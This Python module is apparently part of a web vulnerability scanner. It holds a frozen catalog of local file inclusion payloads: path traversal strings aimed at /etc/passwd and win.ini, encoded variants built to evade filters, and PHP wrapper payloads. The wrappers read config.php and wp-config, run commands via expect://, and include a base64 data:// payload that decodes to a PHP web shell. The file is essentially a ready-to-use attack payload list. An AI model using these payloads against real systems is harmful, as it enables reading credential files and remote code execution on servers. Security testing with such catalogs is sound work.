# -*- coding: utf-8 -*-
"""
Axiom-owned LFI payload catalog (deterministic snapshot of
Aimy tools.payload_engine at waf_name=None).
Core detection logic is preserved; payload generation is the peripheral
input source that was contracted-adapted from live Aimy engine to an
Axiom-owned deterministic catalog.
Invariant: no network I/O lives in this module -- it is a pure data catalog.
"""
from __future__ import annotations

from typing import Dict, List, Optional


# ---------------------------------------------------------------------------
# Frozen LFI payloads: (payload, extras). Aimy generate(...) waf_name=None (16 entries).
# ---------------------------------------------------------------------------
_LFI_TRAVERSAL_FROZEN = [
    ('/../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//..//..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//..//..//..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//..//..//..//..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('/..//..//..//..//..//..//../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..\\\\windows\\\\win.ini', {'indicator': '[fonts]'}),  # payload, extras
    ('..\\\\..\\\\..\\\\windows\\\\win.ini', {'indicator': '[fonts]'}),  # payload, extras
    ('..\\\\..\\\\..\\\\..\\\\..\\\\windows\\\\win.ini', {'indicator': '[fonts]'}),  # payload, extras
    ('../etc/passwd%00', {'indicator': 'root:'}),  # payload, extras
    ('../../etc/passwd%00', {'indicator': 'root:'}),  # payload, extras
    ('../../../etc/passwd%00', {'indicator': 'root:'}),  # payload, extras
    ('../../../../etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..\\..\\..\\windows\\win.ini', {'indicator': '[fonts]'}),  # payload, extras
    ('../../../../etc/passwd%00', {'indicator': 'root:'}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen LFI payloads: (payload, extras). Aimy generate(...) waf_name=None (13 entries).
# ---------------------------------------------------------------------------
_LFI_ENCODED_FROZEN = [
    ('%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%252f..%252f..%252fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%c0%af..%c0%af..%c0%afetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%5c..%5c..%5cwindows\\\\win.ini', {'indicator': '[fonts]'}),  # payload, extras
    ('....//....//....//etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..;/..;/..;/etc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%252f..%252f..%252fetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('..%c0%af..%c0%af..%c0%afetc/passwd', {'indicator': 'root:'}),  # payload, extras
    ('....//....//....//etc/passwd', {'indicator': 'root:'}),  # payload, extras
]  # type: List[Tuple[str, dict]]


# ---------------------------------------------------------------------------
# Frozen LFI payloads: (payload, extras). Aimy generate(...) waf_name=None (26 entries).
# ---------------------------------------------------------------------------
_LFI_PHPWRAP_FROZEN = [
    ('php://filter/convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=index', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=config.php', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=../config', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=../wp-config', {'type': 'base64'}),  # payload, extras
    ('php://filter/read=convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=/etc/hosts', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=/var/www/html/index.php', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=../etc/passwd', {'type': 'base64'}),  # payload, extras
    ('expect://id', {'indicator': 'uid='}),  # payload, extras
    ('expect://whoami', {'indicator': None}),  # payload, extras
    ('data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==', {'type': 'rce'}),  # payload, extras
    ('data://text/plain,<?php echo 123; ?>', {'type': 'rce'}),  # payload, extras
    ('data://text/plain;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaA==', {'type': 'rce'}),  # payload, extras
    ('php://input', {'type': 'rce'}),  # payload, extras
    ('compress.zlib://php://filter/convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=/etc/passwd/resource=1', {'type': 'base64'}),  # payload, extras
    ('php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
    ('php://filter/read=string.rot13/resource=/etc/passwd', {'type': 'rot13'}),  # payload, extras
    ('php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd', {'type': 'iconv'}),  # payload, extras
    ('php://filter/convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
    ('php://filter/read=string.rot13/resource=/etc/passwd', {'type': 'rot13'}),  # payload, extras
    ('php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd', {'type': 'iconv'}),  # payload, extras
    ('data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==', {'type': 'rce'}),  # payload, extras
    ('expect://id', {'indicator': 'uid='}),  # payload, extras
    ('compress.zlib://php://filter/convert.base64-encode/resource=/etc/passwd', {'type': 'base64'}),  # payload, extras
]  # type: List[Tuple[str, dict]]

def generate_lfi_traversal(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic LFI payloads. Aimy generate(...) waf_name=None (16 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _LFI_TRAVERSAL_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_lfi_encoded(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic LFI payloads. Aimy generate(...) waf_name=None (13 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _LFI_ENCODED_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


def generate_lfi_php_wrappers(waf_name: Optional[str] = None) -> List[Dict[str, object]]:
    """Deterministic LFI payloads. Aimy generate(...) waf_name=None (26 entries). Frozen catalog."""
    del waf_name  # catalog frozen at waf_name=None (parity with Aimy default)
    results: List[Dict[str, object]] = []
    for payload, extras in _LFI_PHPWRAP_FROZEN:
        entry: Dict[str, object] = {"payload": payload}
        entry.update(extras)
        results.append(entry)
    return results


